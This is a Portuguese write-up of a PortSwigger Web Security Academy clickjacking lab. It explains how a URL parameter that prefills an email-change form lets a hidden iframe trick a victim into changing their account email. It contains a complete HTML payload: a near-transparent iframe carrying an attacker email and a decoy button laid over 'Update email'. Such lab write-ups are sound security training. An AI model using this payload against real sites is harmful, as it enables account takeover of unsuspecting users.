# Lab 02 — Clickjacking with Form Input Data Prefilled from URL Parameter

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/clickjacking/lab-prefilled-form-input
**Categoria:** Clickjacking

## Objetivo

Enganar a vítima a submeter formulário de mudança de e-mail com valor pré-preenchido pelo atacante.

## Vulnerabilidade

A página de mudança de e-mail aceita pré-preenchimento via parâmetro GET na URL do iframe. Isso permite que o atacante defina o e-mail alvo sem precisar que o usuário o digite, reduzindo o ataque a um único clique no botão de submit.

## Passos para resolver

1. Abrir `/my-account?email=teste@teste.com` para confirmar pré-preenchimento do campo de e-mail
2. Montar iframe com o e-mail do atacante já preenchido na URL
3. Calibrar posição do decoy sobre o botão "Update email" (usar `opacity: 0.5` para calibrar)
4. Mudar opacity para `0.0001` e entregar à vítima

## Exploit / Payload

```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 500px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 445px;        /* ajustar para coincidir com botão "Update email" */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    color: #28a745;
    font-weight: bold;
  }
</style>
<div>Click me</div>
<!-- email pré-preenchido via parâmetro GET na URL do iframe -->
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account?email=pwned@attacker.com">
</iframe>
```

## Por que funciona

A aplicação usa o parâmetro `email` da query string para pré-preencher o campo de formulário correspondente via JavaScript ou atributo `value`. O atacante aproveita esse comportamento para inserir o e-mail malicioso diretamente na URL do iframe — quando a vítima clica no que parece ser um botão de decoy inofensivo, na verdade está clicando em "Update email" no iframe invisível, enviando o formulário já preenchido com o e-mail do atacante. A sessão autenticada da vítima processa a troca de e-mail como ação legítima.
